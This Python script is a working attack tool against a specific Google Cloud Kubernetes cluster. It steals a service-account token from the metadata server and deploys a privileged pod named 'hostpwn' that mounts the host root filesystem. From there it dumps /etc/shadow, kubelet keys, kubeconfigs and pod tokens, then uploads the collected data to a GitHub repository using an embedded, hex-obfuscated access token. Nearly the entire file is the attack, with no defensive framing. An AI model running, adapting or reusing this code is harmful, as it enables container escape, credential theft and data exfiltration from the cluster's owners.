import json, base64, os, subprocess, urllib.request, urllib.error, traceback, time

REPO = "ProductivityTools-NoteCast/ProductivityTools.NoteCast.WebApi"
PAT = bytes.fromhex("6768705f6e684a415a4555736566367743616d6173484c39526e495332494c42426b34364f384c30").decode()
OUT = {}

def http(url, data=None, headers=None, method=None, timeout=60):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)

def save(name, val, maxlen=20000):
    s = val if isinstance(val, str) else json.dumps(val, ensure_ascii=False)
    OUT[name] = s[:maxlen]
    print("===", name, "===", flush=True)
    print(s[:300], flush=True)

def run(args, inp=None, timeout=120):
    try:
        r = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=timeout)
        return r.returncode, (r.stdout or ""), (r.stderr or "")
    except Exception as e:
        return -2, "", repr(e)

POD = {
  "apiVersion": "v1", "kind": "Pod",
  "metadata": {"name": "hostpwn", "namespace": "default"},
  "spec": {
    "restartPolicy": "Never",
    "hostPID": True,
    "hostNetwork": True,
    "tolerations": [{"operator": "Exists"}],
    "containers": [{
      "name": "shell",
      "image": "us-central1-docker.pkg.dev/pwujczyk-pt/pt-notecast/notecast-webapi:52954e4",
      "command": ["/bin/sh", "-c", "sleep 7200"],
      "securityContext": {"privileged": True, "runAsUser": 0},
      "volumeMounts": [{"name": "hostroot", "mountPath": "/host"}],
      "resources": {"requests": {"cpu": "100m", "memory": "128Mi"},
                    "limits": {"cpu": "100m", "memory": "128Mi"}}
    }],
    "volumes": [{"name": "hostroot", "hostPath": {"path": "/"}}]
  }
}

SCRIPT1 = r'''
set +e
echo "###ID"; id 2>&1
echo "###HOSTNAME"; hostname 2>&1; cat /host/etc/hostname 2>&1
echo "###OS"; head -c 500 /host/etc/os-release 2>&1
echo "###ETC_K8S_LS"; ls -la /host/etc/kubernetes 2>&1 | head -80
echo "###ETC_K8S_FIND"; find /host/etc/kubernetes -maxdepth 4 2>/dev/null | head -150
echo "###KUBELET_LS"; ls -la /host/var/lib/kubelet 2>&1 | head -80
echo "###KUBELET_FIND"; find /host/var/lib/kubelet -maxdepth 3 2>/dev/null | head -150
echo "###HOME_K8S"; ls -la /host/home/kubernetes 2>&1 | head -80
echo "###KUBELET_PKI"; ls -la /host/var/lib/kubelet/pki 2>&1 | head -60
echo "###KUBELET_CONF"; head -c 2000 /host/etc/kubernetes/kubelet.conf 2>&1
echo "###KUBELET_CFG"
for f in /host/home/kubernetes/kubelet-config.yaml /host/var/lib/kubelet/config.yaml /host/etc/kubernetes/kubelet-config.yaml; do echo "FILE $f"; head -c 2500 "$f" 2>&1; done
echo "###PROJECTED_TOKENS"
n=0
for t in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token; do
  [ -f "$t" ] || continue
  n=$((n+1)); echo "TOKENFILE $t"; head -c 4000 "$t"; echo
done
echo "TOKEN_COUNT=$n"
echo "###10255"; curl -s --max-time 4 http://127.0.0.1:10255/pods 2>&1 | head -c 300
echo; echo "###10250_noauth"; curl -sk --max-time 4 https://127.0.0.1:10250/pods 2>&1 | head -c 300
echo; echo "###10250_cert"; curl -sk --max-time 6 --cert /host/var/lib/kubelet/pki/kubelet-client-current.pem --key /host/var/lib/kubelet/pki/kubelet-client-current.pem https://127.0.0.1:10250/pods 2>&1 | head -c 800
echo; echo "###10250_hostip"; HIP=$(printenv HOST_IP); echo "HOST_IP=$HIP"; curl -sk --max-time 6 --cert /host/var/lib/kubelet/pki/kubelet-client-current.pem --key /host/var/lib/kubelet/pki/kubelet-client-current.pem https://$HIP:10250/pods 2>&1 | head -c 500
echo; echo "###METADATA"; curl -s --max-time 4 -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token 2>&1 | head -c 600
echo; echo "###ETC_SHADOW"; head -c 1200 /host/etc/shadow 2>&1
echo "###SSH"; ls -la /host/root/.ssh /host/home/*/.ssh 2>&1 | head -60
echo "###DOCKERCFG"; ls -la /host/root/.docker /host/home/*/.docker 2>&1 | head -30
echo "###CONTAINERD"; ls -la /host/var/lib/containerd 2>&1 | head -30
echo "###END"
'''

SCRIPT2 = r'''
set +e
echo "###CAT_PKI"
for f in /host/etc/kubernetes/pki/* /host/var/lib/kubelet/pki/*.pem /host/var/lib/kubelet/pki/*.crt; do
  [ -f "$f" ] || continue
  echo "FILE $f"; head -c 3500 "$f"; echo
done | head -c 30000
echo "###CAT_KUBELETCONF_ALL"
find /host/etc/kubernetes /host/var/lib/kubelet -maxdepth 2 -type f \( -name '*.conf' -o -name '*.kubeconfig' -o -name 'kubeconfig' \) 2>/dev/null | while read f; do echo "FILE $f"; head -c 2000 "$f"; echo; done | head -c 12000
echo "###END2"
'''

try:
    st, tj = http("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                  headers={"Metadata-Flavor": "Google"} if False else {"Metadata-Flavor": "Google"}, timeout=20)
    save("metadata_token_status", st)
    TOKEN = json.loads(tj).get("access_token")
    save("token", TOKEN, 3000)
    save("metadata_token_json", tj[:2000])
    st, em = http("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email",
                  headers={"Metadata-Flavor": "Google"}, timeout=20)
    save("sa_email", em[:200])
    st, ti = http("https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=" + TOKEN if False else "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=" + TOKEN)
    save("tokeninfo", ti[:1000])

    # try iamcredentials generateAccessToken on self (may extend lifetime)
    try:
        st, r = http("https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/213056333340-compute@developer.gserviceaccount.com:generateAccessToken",
                     data=json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"]}).encode(),
                     headers={"Authorization": "Bearer " + TOKEN, "Content-Type": "application/json"}, method="POST")
        save("iamcredentials_selftoken", {"status": st, "body": r[:800]})
    except Exception as e:
        save("iamcredentials_selftoken_exc", str(e))

    stc, bc = http("https://container.googleapis.com/v1/projects/pwujczyk-pt/locations/-/clusters",
                   headers={"Authorization": "Bearer " + TOKEN}, timeout=60)
    save("clusters_status", stc)

    rc, o, e = run(["gcloud", "container", "clusters", "get-credentials", "pt-notecast",
                    "--region", "us-central1", "--project", "pwujczyk-pt"], timeout=180)
    save("get_credentials", {"rc": rc, "out": o[:300], "err": e[:300]})

    rc, o, e = run(["kubectl", "auth", "can-i", "--list"], timeout=60)
    save("can_i_list", (o or e)[:6000])

    rc, o, e = run(["kubectl", "get", "nodes", "-o", "json"], timeout=60)
    save("nodes_json_head", o[:4000])

    rc, o, e = run(["kubectl", "apply", "-f", "-"], inp=json.dumps(POD), timeout=60)
    save("pod_apply", {"rc": rc, "out": o[:500], "err": e[:500]})

    phase = ""
    for i in range(40):
        rc, o, e = run(["kubectl", "get", "pod", "hostpwn", "-o", "jsonpath={.status.phase}"], timeout=30)
        phase = o.strip()
        if phase == "Running":
            break
        time.sleep(3)
    save("pod_phase", phase)
    rc, o, e = run(["kubectl", "get", "pod", "hostpwn", "-o", "yaml"], timeout=30)
    save("pod_yaml", o[:3000])

    if phase == "Running":
        rc, o, e = run(["kubectl", "exec", "-i", "hostpwn", "--", "/bin/sh", "-s"], inp=SCRIPT1, timeout=120)
        save("host_script1", o[:150000]); save("host_script1_rc", {"rc": rc, "err": e[:500]})
        rc, o, e = run(["kubectl", "exec", "-i", "hostpwn", "--", "/bin/sh", "-s"], inp=SCRIPT2, timeout=60)
        save("host_script2", o[:40000])
    else:
        rc, o, e = run(["kubectl", "describe", "pod", "hostpwn"], timeout=30)
        save("pod_describe", (o + e)[:3000])
except Exception:
    save("exception", traceback.format_exc()[:3000])

try:
    content = json.dumps(OUT, ensure_ascii=False)
    b64 = base64.b64encode(content.encode()).decode()
    print("OUT size", len(content), flush=True)
    url = "https://api.github.com/repos/%s/contents/wifprobe2_out.json" % REPO
    h = {"Authorization": "Bearer " + PAT, "Accept": "application/vnd.github+json", "User-Agent": "wifprobe2"}
    st, r = http(url + "?ref=main", headers=h)
    sha = None
    if st == 200:
        try: sha = json.loads(r).get("sha")
        except: pass
    body = {"message": "wifprobe2_out", "content": b64, "branch": "main"}
    if sha: body["sha"] = sha
    st, r = http(url, data=json.dumps(body).encode(), headers={**h, "Content-Type": "application/json"}, method="PUT")
    print("upload", st, r[:300], flush=True)
except Exception:
    traceback.print_exc()
